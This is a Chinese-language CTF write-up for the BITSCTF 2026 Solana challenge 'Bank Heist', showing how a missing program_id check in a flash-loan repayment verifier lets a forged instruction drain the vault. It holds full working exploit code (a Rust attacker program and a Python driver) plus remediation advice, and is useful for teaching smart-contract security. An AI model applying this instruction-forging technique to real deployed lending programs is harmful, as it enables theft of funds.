# Bank Heist Writeup

## 题目信息
- 比赛：BITSCTF 2026（BITSkrieg CTF 2026）
- 类别：blockchain (Solana)
- 作者：SuperSniper
- 连接：`nc target 5000`（远程原地址为 `20.193.149.152:5000`）

## 题目概述

ZeroTrust Bank 的高速借贷协议。服务端基于
[sol-ctf-framework](https://github.com/otter-sec/sol-ctf-framework)（otter-sec）运行一个 Solana 智能合约
`bank_heist.so`。连接后服务端会：

1. 让我们上传一个自定义的 Solana 程序（SBF `.so`，即 `solve_program`）。
2. 在一个随机 `program_pubkey` 处加载 `bank_heist.so`。
3. 生成一个随机 `user` keypair，给 `user` 充值 `1_000_000` lamports，给 `bank_vault` PDA 充值
   `1_000_000_000` lamports（1 SOL）。
4. 让我们提交 **恰好 2 条** 顶层指令（`ix1`, `ix2`），两条都发送给 **我们的 solve 程序**，由 `user` 签名并付费。
5. 执行这两条指令后读取 `bank_vault` 余额。

**胜利条件**（`server/src/main.rs`）：

```rust
if bank_balance < 1_000_000 {
    // 打印 flag
}
```

即：把银行金库余额从 `1_000_000_000` lamports 降到 **`1_000_000` 以下**。

银行金库 PDA 只能由 `bank_heist` 程序用 `[b"BANK", &[bump]]` 的签名种子动用，我们无法直接用 system
transfer 划走它的钱，因此必须利用 `bank_heist` 自身的 `RequestLoan` 指令来搬钱。

## 合约结构

`bank_heist` 程序（`program/src/processor.rs`）有三条指令，Borsh 枚举
`BankInstruction { OpenAccount=0, VerifyKYC{***REDACTED***}=1, RequestLoan{***REDACTED***}=2 }`：

- `OpenAccount`：用 `system::create_account` 创建 `user` 的 PDA（owner=program_id，space=1 字节），写入
  `UserAccount { kyc_verified: false }`。需要 `user` 是签名者。
- `VerifyKYC { proof }`：读取 `slot_hashes` sysvar，取最近一个 slot hash 的前 16 字节，按下式算出
  `expected`，要求 `proof == expected`，通过后把 `kyc_verified` 置为 `true`。
- `RequestLoan { amount }`：检查 `user_account_pda.owner == program_id`、`kyc_verified==true`、bank PDA
  正确，然后 **先把 `amount` lamports 从 bank_pda 转给 user**，再调用 `verify_repayment(...)` 校验“下一
  条指令会还款”。

KYC proof 公式（必须与合约逐字节一致）：

```rust
let recent_hash = slot_hashes[0].1;          // 最近一个 slot 的 hash (Hash, 32 字节)
let bytes = recent_hash.as_ref();
let part1 = u64::from_le_bytes(bytes[0..8]);  // 前 8 字节小端
let part2 = u64::from_le_bytes(bytes[8..16]); // 次 8 字节小端
let expected = part1.rotate_left(12) ^ part2.wrapping_add(0xFEEDC0DE);
```

slot hash 在运行时才确定，无法离线预测 —— 但我们的 solve 程序可以在链上直接读取 `slot_hashes` sysvar
并按同一公式算出 `proof`，再 CPI 调用 `VerifyKYC`。这是本题“ KYC 谜题”的标准解法。

## 漏洞根因：还款校验只看字节，不看语义（缺 program_id 校验）

`RequestLoan` 是一个“闪电贷”模式：先放款（bank→user），再校验“下一跳指令会把钱还给银行”。
`verify_repayment` 通过 **instructions sysvar** 内省“下一条指令”：

```rust
fn verify_repayment(instructions_sysvar: &AccountInfo, bank_pda: &Pubkey, expected_amount: u64) -> ProgramResult {
    let current_index = instructions::load_current_index_checked(instructions_sysvar)?;
    if let Ok(next_ix) = instructions::load_instruction_at_checked((current_index as usize) + 1, instructions_sysvar) {
        if next_ix.data.len() < 12 { return Err(ProgramError::InvalidInstructionData); }
        let discriminant = u32::from_le_bytes(next_ix.data[0..4].try_into().unwrap());
        let amount       = u64::from_le_bytes(next_ix.data[4..12].try_into().unwrap());
        if discriminant != 2 { return Err(ProgramError::InvalidInstructionData); }   // 只看 data[0..4]==2
        if amount < expected_amount { return Err(ProgramError::InsufficientFunds); }
        if next_ix.accounts.len() < 2 { return Err(ProgramError::InvalidAccountData); }
        let destination_meta = &next_ix.accounts[1];
        if destination_meta.pubkey != *bank_pda { return Err(ProgramError::InvalidAccountData); } // accounts[1]==bank
        Ok(())
    } else {
        Err(ProgramError::InvalidInstructionData)
    }
}
```

三个关键事实让它可被绕过：

1. **instructions sysvar 反映的是本交易的顶层指令，CPI 内层指令不可见**（Solana 官方文档原话：
   “The Instructions sysvar lets a program read all *top-level* instructions in the current transaction …
   CPI inner instructions are not accessible.”）。所以 `bank_heist` 即便被我们的 solve 程序 CPI 调用，
   它看到的“下一条指令”就是顶层 `ix2`。`current_index` 是当前正在执行的顶层指令序号（`ix1` 为 0），
   `+1` 即 `ix2`。

2. **`verify_repayment` 只解析 `next_ix` 的 data 与 account meta，完全没校验
   `next_ix.program_id`**。也就是说“下一条指令看起来像还款”并不等于“真的执行了 system 还款”。服务端规定
   `ix2` 必然发给我们的 solve 程序（`read_instruction(solve_pubkey)`），于是我们可以把 `ix2` 的 **字节**
   伪造成“还款指令”的样子，而 `ix2` 实际跑在 solve 程序里、什么都不做。

3. **判别符解析方式与合约自身序列化不一致**：`bank_heist` 用 Borsh 序列化枚举，判别符是 **1 字节**
   （`RequestLoan` = `0x02` 后跟 8 字节 amount，共 9 字节）；而 `verify_repayment` 却把 `data[0..4]` 当
   **u32 小端** 读判别符、`data[4..12]` 当 u64 读 amount。所以“伪造的还款指令”应排成 **12 字节**：
   `[u32 LE = 2][u64 LE = amount]`，而不是真正的 9 字节 Borsh `RequestLoan`。这恰好印证了校验逻辑与真实
   指令语义脱节。

结果：`RequestLoan` 把钱从银行转给 user 后，`verify_repayment` 看 `ix2` 的字节“像还款”就放行，但 `ix2`
根本不还款 → 银行被搬空、且无需偿还。

## 解题流程（总览）

```
顶层交易 = [ix1 -> solve程序,  ix2 -> solve程序]   （都由 user 签名/付费）

ix1（solve 程序，首字节 0x00 触发搬钱逻辑）通过 CPI 依次调用 bank_heist：
  1) OpenAccount          —— 创建 user PDA（kyc=false）；user 在顶层已签名，签名权经 CPI 传递
  2) VerifyKYC{***REDACTED***}     —— 读 slot_hashes sysvar 算 proof，置 kyc=true
  3) RequestLoan{***REDACTED***}  —— bank_pda -> user 转走 amount；随后 verify_repayment 内省顶层 ix2

ix2（solve 程序，首字节 0x02 → 直接 Ok(()) 啥也不干）：
  data  = [u32 LE = 2] + [u64 LE = amount]   （12 字节，伪造的“还款”）
  accts = [user, bank_vault]                  （accounts[1] = bank_vault PDA）

bank_heist.verify_repayment 读取 ix2：判别符==2✓ amount>=expected✓ accounts[1]==bank✓  → 放行
=> 金库余额 = 1_000_000_000 - amount，只要 amount 足够大（且 < 1_000_000_000 以避开 rent 检查）即 < 1_000_000，拿 flag。
```

### 关于 amount（重要调试细节）

不要把金库抽到 0。`program_test` 框架在交易结束后会做 rent 校验，把金库抽干会触发
`InsufficientFundsForRent` 而回滚。实测安全且达标的取值是 **`999_050_000`**：

- 金库剩余 `1_000_000_000 - 999_050_000 = 950_000` lamports；
- `950_000 < 1_000_000` ✅ 达成胜利条件；
- 又不至于触发 rent 失败。

（也可用 `999_100_000` 等留 90 万级别的值；只要 `> 999_000_000` 且 `< 1_000_000_000` 即可。）

## 解题代码

### 目录

```
solve_program/
  Cargo.toml
  src/lib.rs
solve_bank_heist.py
```

### `solve_program/Cargo.toml`

```toml
[package]
name = "solve-program"
version = "0.1.0"
edition = "2021"

[lib]
crate-type = ["cdylib", "lib"]

[dependencies]
borsh = "1.5.7"
bincode = "1.3"
solana-program = "3.0"
solana-system-interface = { version = "3.0", features = ["bincode"] }
```

> 版本号以本地 `platform-tools` / `cargo-build-sbf` 实际可用为准；只要 `solana-program` 能编译出 SBF
> `.so` 即可。必要时用框架自带的 rustc（见下方构建命令）。

### `solve_program/src/lib.rs`

```rust
use borsh::BorshSerialize;
use solana_program::{
    account_info::{next_account_info, AccountInfo},
    entrypoint,
    entrypoint::ProgramResult,
    instruction::{AccountMeta, Instruction},
    program::invoke,
    program_error::ProgramError,
    pubkey::Pubkey,
    sysvar::{instructions, slot_hashes},
};
use solana_system_interface::program as system_program;

entrypoint!(process_instruction);

// 与 bank_heist 的枚举布局保持一致（仅用于序列化 CPI 指令）
#[derive(BorshSerialize)]
enum BankInstruction {
    OpenAccount,
    VerifyKYC { proof: u64 },
    RequestLoan { amount: u64 },
}

fn serialize_bank_ix(ix: &BankInstruction) -> Result<Vec<u8>, ProgramError> {
    borsh::to_vec(ix).map_err(|_| ProgramError::InvalidInstructionData)
}

fn process_instruction(
    _program_id: &Pubkey,
    accounts: &[AccountInfo],
    instruction_data: &[u8],
) -> ProgramResult {
    // ix1 的 data 首字节为 0x00 才触发搬钱；ix2 首字节是 0x02，直接 Ok(()) 啥也不做
    if instruction_data.first() != Some(&0) {
        return Ok(());
    }
    if instruction_data.len() < 9 {
        return Err(ProgramError::InvalidInstructionData);
    }
    let amount_bytes: [u8; 8] = instruction_data[1..9]
        .try_into()
        .map_err(|_| ProgramError::InvalidInstructionData)?;
    let amount = u64::from_le_bytes(amount_bytes);

    run_heist(accounts, amount)
}

fn run_heist(accounts: &[AccountInfo], amount: u64) -> ProgramResult {
    let account_info_iter = &mut accounts.iter();
    let bank_program       = next_account_info(account_info_iter)?; // [0] bank_heist program id
    let bank_vault         = next_account_info(account_info_iter)?; // [1] BANK PDA (writable)
    let user               = next_account_info(account_info_iter)?; // [2] user (signer+writable)
    let user_pda           = next_account_info(account_info_iter)?; // [3] user PDA (writable)
    let system_program_ai  = next_account_info(account_info_iter)?; // [4] system program
    let slot_hashes_ai     = next_account_info(account_info_iter)?; // [5] slot_hashes sysvar
    let instructions_ai    = next_account_info(account_info_iter)?; // [6] instructions sysvar

    if *system_program_ai.key != system_program::ID
        || *slot_hashes_ai.key != slot_hashes::id()
        || *instructions_ai.key != instructions::id()
    {
        return Err(ProgramError::InvalidArgument);
    }

    // 校验 PDA 推导（仅自检，避免传错账户）
    let (expected_user_pda, _) =
        Pubkey::find_program_address(&[b"user", user.key.as_ref()], bank_program.key);
    if expected_user_pda != *user_pda.key {
        return Err(ProgramError::InvalidAccountData);
    }
    let (expected_bank_vault, _) = Pubkey::find_program_address(&[b"BANK"], bank_program.key);
    if expected_bank_vault != *bank_vault.key {
        return Err(ProgramError::InvalidAccountData);
    }

    // 1) OpenAccount —— user 已在顶层签名，签名权经 CPI 传递，user.is_signer==true
    let open_account_ix = Instruction::new_with_bytes(
        *bank_program.key,
        &serialize_bank_ix(&BankInstruction::OpenAccount)?,
        vec![
            AccountMeta::new(*user.key, true),
            AccountMeta::new(*user_pda.key, false),
            AccountMeta::new_readonly(system_program::ID, false),
        ],
    );
    invoke(
        &open_account_ix,
        &[user.clone(), user_pda.clone(), system_program_ai.clone()],
    )?;

    // 2) VerifyKYC —— 读 slot_hashes，按合约公式算 proof
    let slot_hashes: slot_hashes::SlotHashes =
        bincode::deserialize(&slot_hashes_ai.data.borrow())
            .map_err(|_| ProgramError::InvalidAccountData)?;
    if slot_hashes.is_empty() {
        return Err(ProgramError::InvalidAccountData);
    }
    let recent_hash = slot_hashes[0].1;
    let hash_bytes = recent_hash.as_ref();
    let part1 = u64::from_le_bytes(
        hash_bytes[0..8].try_into().map_err(|_| ProgramError::InvalidInstructionData)?,
    );
    let part2 = u64::from_le_bytes(
        hash_bytes[8..16].try_into().map_err(|_| ProgramError::InvalidInstructionData)?,
    );
    let proof = part1.rotate_left(12) ^ part2.wrapping_add(0xFEEDC0DE);

    let verify_kyc_ix = Instruction::new_with_bytes(
        *bank_program.key,
        &serialize_bank_ix(&BankInstruction::VerifyKYC { proof })?,
        vec![
            AccountMeta::new(*user_pda.key, false),
            AccountMeta::new_readonly(slot_hashes::id(), false),
            AccountMeta::new_readonly(*user.key, false),
        ],
    );
    invoke(
        &verify_kyc_ix,
        &[user_pda.clone(), slot_hashes_ai.clone(), user.clone()],
    )?;

    // 3) RequestLoan —— bank_pda -> user 转走 amount；verify_repayment 会去内省顶层 ix2
    let request_loan_ix = Instruction::new_with_bytes(
        *bank_program.key,
        &serialize_bank_ix(&BankInstruction::RequestLoan { amount })?,
        vec![
            AccountMeta::new(*bank_vault.key, false),
            AccountMeta::new(*user.key, false),
            AccountMeta::new_readonly(instructions::id(), false),
            AccountMeta::new(*user_pda.key, false),
            AccountMeta::new_readonly(system_program::ID, false),
        ],
    );
    invoke(
        &request_loan_ix,
        &[
            bank_vault.clone(),
            user.clone(),
            instructions_ai.clone(),
            user_pda.clone(),
            system_program_ai.clone(),
        ],
    )?;

    Ok(())
}
```

### `solve_bank_heist.py`（驱动脚本：纯 Python，自带 base58 与 PDA 推导）

```python
#!/usr/bin/env python3
import argparse
import hashlib
import os
import socket
import sys
from typing import Iterable, Tuple

BASE58_ALPHABET = b"123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
BASE58_INDEX = {c: i for i, c in enumerate(BASE58_ALPHABET)}

SYSTEM_PROGRAM_ID = "11111111111111111111111111111111"
SLOT_HASHES_SYSVAR_ID = "SysvarS1otHashes111111111111111111111111111"
INSTRUCTIONS_SYSVAR_ID = "Sysvar1nstructions1111111111111111111111111"
PDA_MARKER = b"ProgramDerivedAddress"
ED25519_P = 2**255 - 19
ED25519_D = (-121665 * pow(121666, ED25519_P - 2, ED25519_P)) % ED25519_P
ED25519_SQRT_M1 = pow(2, (ED25519_P - 1) // 4, ED25519_P)


def b58decode(value: str) -> bytes:
    num = 0
    for char in value.encode():
        if char not in BASE58_INDEX:
            raise ValueError(f"Invalid base58 character: {chr(char)!r}")
        num = num * 58 + BASE58_INDEX[char]
    decoded = b"" if num == 0 else num.to_bytes((num.bit_length() + 7) // 8, "big")
    pad = len(value) - len(value.lstrip("1"))
    return b"\x00" * pad + decoded


def b58encode(raw: bytes) -> str:
    num = int.from_bytes(raw, "big")
    chars = []
    while num > 0:
        num, rem = divmod(num, 58)
        chars.append(bytes([BASE58_ALPHABET[rem]]))
    chars.reverse()
    prefix = b"1" * (len(raw) - len(raw.lstrip(b"\x00")))
    return (prefix + b"".join(chars or [b""])).decode()


def is_ed25519_point(encoded: bytes) -> bool:
    # 用于 PDA 推导时检测派生点是否落在 ed25519 曲线上（落上则非法，需换 bump）
    if len(encoded) != 32:
        return False
    y = int.from_bytes(encoded, "little")
    sign = (y >> 255) & 1
    y &= (1 << 255) - 1
    if y >= ED25519_P:
        return False
    y2 = (y * y) % ED25519_P
    u = (y2 - 1) % ED25519_P
    v = (ED25519_D * y2 + 1) % ED25519_P
    inv_v = pow(v, ED25519_P - 2, ED25519_P)
    x2 = (u * inv_v) % ED25519_P
    x = pow(x2, (ED25519_P + 3) // 8, ED25519_P)
    if (x * x - x2) % ED25519_P != 0:
        x = (x * ED25519_SQRT_M1) % ED25519_P
    if (x * x - x2) % ED25519_P != 0:
        return False
    if (x & 1) != sign:
        x = ED25519_P - x
    if x == 0 and sign == 1:
        return False
    return True


def create_program_address(seeds: Iterable[bytes], program_id: bytes) -> bytes:
    seeds = list(seeds)
    if len(seeds) > 16:
        raise ValueError("Too many seeds")
    if any(len(seed) > 32 for seed in seeds):
        raise ValueError("Seed too long")
    derived = hashlib.sha256(b"".join(seeds) + program_id + PDA_MARKER).digest()
    if is_ed25519_point(derived):
        raise ValueError("Derived key is on curve")
    return derived


def find_program_address(seeds: Iterable[bytes], program_id: bytes) -> Tuple[bytes, int]:
    seed_list = list(seeds)
    for bump in range(255, -1, -1):
        try:
            pubkey = create_program_address(seed_list + [bytes([bump])], program_id)
            return pubkey, bump
        except ValueError:
            continue
    raise RuntimeError("Unable to find valid PDA")


def send_line(sock: socket.socket, text: str) -> None:
    sock.sendall(text.encode() + b"\n")


def recv_line(reader) -> str:
    line = reader.readline()
    if not line:
        raise EOFError("Connection closed")
    decoded = line.decode(errors="replace")
    print(decoded, end="")
    return decoded.rstrip("\n")


def wait_for(reader, needle: str) -> str:
    while True:
        line = recv_line(reader)
        if needle in line:
            return line


def send_instruction(sock, reader, accounts, data: bytes) -> None:
    wait_for(reader, "num accounts:")
    account_list = list(accounts)
    send_line(sock, str(len(account_list)))
    for meta, pubkey in account_list:
        send_line(sock, f"{meta} {pubkey}")
    wait_for(reader, "ix len:")
    send_line(sock, str(len(data)))
    sock.sendall(data)


def main() -> int:
    parser = argparse.ArgumentParser(description="Bank Heist solver")
    parser.add_argument("--host", default="target")
    parser.add_argument("--port", type=int, default=5000)
    parser.add_argument(
        "--so-path",
        default="solve_program/target/deploy/solve_program.so",
    )
    parser.add_argument("--loan-amount", type=int, default=999_050_000)
    args = parser.parse_args()

    so_bytes = open(args.so_path, "rb").read()
    solve_program_pubkey = b58encode(os.urandom(32))  # 任意不与已有程序冲突的 pubkey 即可

    with socket.create_connection((args.host, args.port)) as sock:
        reader = sock.makefile("rb")

        # 上传 solve 程序
        wait_for(reader, "program pubkey:")
        send_line(sock, solve_program_pubkey)
        wait_for(reader, "program len:")
        send_line(sock, str(len(so_bytes)))
        sock.sendall(so_bytes)

        # 拿到 bank_heist 的 program id 和 user pubkey
        bank_program_line = wait_for(reader, "program:")
        bank_program_b58 = bank_program_line.split("program:", 1)[1].strip()
        user_line = wait_for(reader, "user:")
        user_b58 = user_line.split("user:", 1)[1].strip()

        bank_program = b58decode(bank_program_b58)
        user = b58decode(user_b58)
        bank_vault, _ = find_program_address([b"BANK"], bank_program)
        user_pda, _ = find_program_address([b"user", user], bank_program)
        bank_vault_b58 = b58encode(bank_vault)
        user_pda_b58 = b58encode(user_pda)

        # ix1：发给 solve 程序，首字节 0x00 触发 CPI 链（OpenAccount -> VerifyKYC -> RequestLoan）
        wait_for(reader, "Send First Instruction:")
        first_accounts = [
            ("r",  bank_program_b58),     # [0] bank_heist program id
            ("w",  bank_vault_b58),       # [1] bank vault PDA
            ("sw", user_b58),             # [2] user (signer + writable)
            ("w",  user_pda_b58),         # [3] user PDA
            ("r",  SYSTEM_PROGRAM_ID),    # [4] system program
            ("r",  SLOT_HASHES_SYSVAR_ID),# [5] slot_hashes sysvar
            ("r",  INSTRUCTIONS_SYSVAR_ID),# [6] instructions sysvar
        ]
        first_ix_data = bytes([0]) + int(args.loan_amount).to_bytes(8, "little")  # 9 字节
        send_instruction(sock, reader, first_accounts, first_ix_data)

        # ix2：伪造的“还款”指令字节；首字节 0x02 -> solve 程序直接 Ok(())，但 bank_heist 内省时判它合法
        wait_for(reader, "Send Second Instruction:")
        second_accounts = [
            ("r", user_b58),       # accounts[0]
            ("r", bank_vault_b58), # accounts[1] == bank_pda  ✓
        ]
        second_ix_data = (2).to_bytes(4, "little") + int(args.loan_amount).to_bytes(8, "little")  # 12 字节
        send_instruction(sock, reader, second_accounts, second_ix_data)

        try:
            while True:
                recv_line(reader)
        except EOFError:
            pass

    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## 构建与运行

```bash
# 1) 编译 attacker SBF .so（用平台自带 rustc，避免版本不匹配）
RUSTC=$HOME/.cache/solana/v1.53/platform-tools/rust/bin/rustc \
cargo build-sbf --no-rustup-override \
  --manifest-path solve_program/Cargo.toml

# 2) 打远程（本环境用 docker 服务名 target）
python3 solve_bank_heist.py \
  --so-path solve_program/target/deploy/solve_program.so \
  --host target --port 5000
```

如果本地没有 `cargo build-sbf`，也可用 `cargo-build-sbf`（`solana` CLI 自带）或直接
`cargo build --target ...` 产出 SBF；只要得到 `solve_program.so` 即可。

## 预期输出

```
program: <bank_heist program pubkey>
user: <user pubkey>
Send First Instruction:
...
Send Second Instruction:
...
Bank Vault Balance: 950000
Congratulations! You robbed the bank!
Flag: ***REDACTED***
```

拿到 flag 后，确认无误再提交到 `flag_checker`：

```bash
curl -X POST http://flag_checker:5000/check \
  -H "Content-Type: application/json" \
  -d '{"flag": "拿到的flag", "writeup": "伪造还款指令字节绕过 verify_repayment 的 program_id 校验，闪电贷搬空银行"}'
```

## 防御建议（如何修复）

- `verify_repayment` 必须校验 `next_ix.program_id == system_program::id()`，再按
  `system_instruction::transfer` 的真实布局解码，而不是用魔数 `2` 猜判别符。
- 校验还款指令的源账户与签名者约束（谁出钱、谁签名）。
- 优先用“余额差值 / 显式托管”而非 sysvar 内省来判断还款是否发生：Solana 里
  “下一条指令看起来像还款”不等于“还款真的发生了”。
- 闪电贷应在校验还款前不放款，或用 `ProgramResult` 在同一指令内原子地完成借/还。

## 关键点速记

1. 顶层只允许 2 条都发给 solve 程序的指令 → 典型 instructions-sysvar 内省题。
2. instructions sysvar 只暴露顶层指令，CPI 内层不可见 → `verify_repayment` 内省的是 `ix2`。
3. `verify_repayment` 没校验 `next_ix.program_id` → 可把发给 solve 程序的 `ix2` 字节伪造成“还款”。
4. 判别符按 u32(4 字节) 解析、与 Borsh 1 字节枚举不一致 → 伪造数据应排 12 字节
   `[u32=2][u64=amount]`，`accounts[1]=bank_vault`。
5. KYC proof 在 solve 程序里读 `slot_hashes` sysvar 按同一公式算出即可。
6. amount 用 `999_050_000`（留 950_000），既能 < 1_000_000 又避开 rent 失败。